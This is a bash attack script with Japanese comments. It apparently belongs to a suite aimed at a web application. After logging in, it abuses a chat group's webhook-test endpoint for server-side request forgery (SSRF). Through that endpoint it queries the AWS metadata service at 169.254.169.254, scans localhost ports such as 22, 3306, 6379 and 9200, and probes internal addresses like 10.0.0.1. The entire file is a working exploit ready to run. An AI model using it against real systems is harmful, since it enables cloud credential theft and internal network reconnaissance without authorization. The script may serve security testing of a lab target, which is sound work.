#!/bin/bash
# SSRF: Webhook疎通確認機能を悪用して内部ネットワークをスキャン

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== SSRF ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# チャットグループ ID を取得
log "チャットグループを取得..."
CHAT=$(get "/chat")
GROUP_ID=$(echo "$CHAT" | grep -oP '/chat/groups/\K\d+' | head -1)
if [ -z "$GROUP_ID" ]; then
    warn "チャットグループが見つからない。グループを作成..."
    CSRF=$(get_csrf "/chat/groups/create")
    curl -s -o /dev/null \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/chat/groups" \
        -d "_token=${CSRF}&name=テストグループ"
    CHAT=$(get "/chat")
    GROUP_ID=$(echo "$CHAT" | grep -oP '/chat/groups/\K\d+' | head -1)
fi
ok "グループ ID: $GROUP_ID"
sleep_delay

webhook_test() {
    local url="$1"
    curl -s \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/chat/groups/$GROUP_ID/webhook-test" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"$url\"}"
}

# SSRF: AWS メタデータサービス
log "SSRF: AWS メタデータサービスへのアクセス試行..."
RESP=$(webhook_test "http://169.254.169.254/latest/meta-data/")
ok "メタデータサービス応答: $RESP"
sleep_delay

# SSRF: localhost ポートスキャン
log "SSRF: localhost のポートスキャン..."
for PORT in 22 80 3306 6379 8080 9200; do
    RESP=$(webhook_test "http://localhost:$PORT")
    ok "localhost:$PORT → $RESP"
    sleep 0.3
done
sleep_delay

# SSRF: 内部ネットワーク探索
log "SSRF: 内部ネットワーク探索..."
for IP in "10.0.0.1" "172.17.0.1" "192.168.1.1"; do
    RESP=$(webhook_test "http://$IP/")
    ok "$IP → $RESP"
    sleep 0.3
done

log "SSRF 攻撃完了"
